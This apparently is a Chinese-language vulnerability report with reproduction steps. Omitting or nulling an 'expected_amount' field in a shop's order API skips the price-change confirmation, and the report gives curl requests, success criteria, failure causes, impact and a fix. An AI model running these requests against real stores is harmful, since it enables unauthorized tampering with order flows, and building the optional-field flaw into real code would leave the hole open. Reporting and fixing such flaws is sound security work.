# expected_amount 可省略 → 价格变更确认被跳过

## 前置条件
- 商城存在选座锁 `/shop/locks`、报价 `/shop/quote`、下单 `/shop/orders`。
- 同一出口 IP 未被“待付款订单/选座并发”限流（否则 429/409）。
- 锁 TTL ≈59s，锁座与下单必须使用同一 cookie jar（`shop_holder`）。

## 步骤

1) 锁座：
```bash
curl -s -c jar.txt -X POST 'https://<HOST>/shop/locks' \
  -H 'Content-Type: application/json' \
  -d '{"team_id":13,"seat_kind":"long","email":"<EMAIL>"}'
# → 200 {"ok":true,...,"expires_in":59} + Set-Cookie: shop_holder=...
```

2) 对照：客户端带错误金额（应被拒）：
```bash
curl -s -b jar.txt -X POST 'https://<HOST>/shop/orders' \
  -H 'Content-Type: application/json' \
  -d '{"team_id":13,"seat_kind":"long","email":"<EMAIL>","months":1,"code":"","expected_amount":"0.01","tax_included":false,"invoice":null}'
# → HTTP 400 {"detail":"价格变了，现在是 130.00 元，请重新确认"}
```

3) 省略 expected_amount：
```bash
curl -s -b jar.txt -X POST 'https://<HOST>/shop/orders' \
  -H 'Content-Type: application/json' \
  -d '{"team_id":13,"seat_kind":"long","email":"<EMAIL>","months":1,"code":"","tax_included":false,"invoice":null}'
# → HTTP 200 {"ok":true,"order":{...},"pay_url":"https://openapi.alipay.com/gateway.do?...total_amount%22%3A%22130.00%22..."}
```

4) 传 null 同效：
```bash
# body 同上，加 "expected_amount":null → 200，total_amount 仍 130.00
```

5) 验证金额不被篡改：
```bash
# months=36 + expected_amount=130.00 → 400，服务端重算 4680.00
```

6) 订单侧复核：
```bash
# GET /shop/my-orders（同会话）→ order_id、stage、amount=130.00
```

## 判据
- 带错误金额 → 400 “价格变了，现在 X 元，请重新确认”。
- 字段缺失或为 `null` → 200，订单创建成功。
- 支付表单/订单详情金额 = 服务端重算值（不是客户端提交值）→ 仅绕过确认，无少付。
- `months` 改变后金额随服务端重算变化 → 证明金额未取客户端。

## 常见失败原因
- 锁过期（>59s）或换 IP → 409/429，重新锁座。
- body 缺 `months`/`code`/`tax_included` 等必填字段 → 422，与本题无关。
- `expected_amount:""` 空串可能仍触发校验；必须用“缺失”或 `null`。
- 服务端已强制必填 → 缺失直接 422/400，说明已修复。
- 请求间隔过短被 nginx 限速 → 3–4s/次。

## 影响
绕过价格变更的二次确认，订单按服务端价生成。单独不造成资金损失；与支付回调/验签缺陷、订单状态接口缺陷组合时可放大。修复：`expected_amount` 服务端必填且与重算值强比对，订单落 quote 快照并对差异返回 409。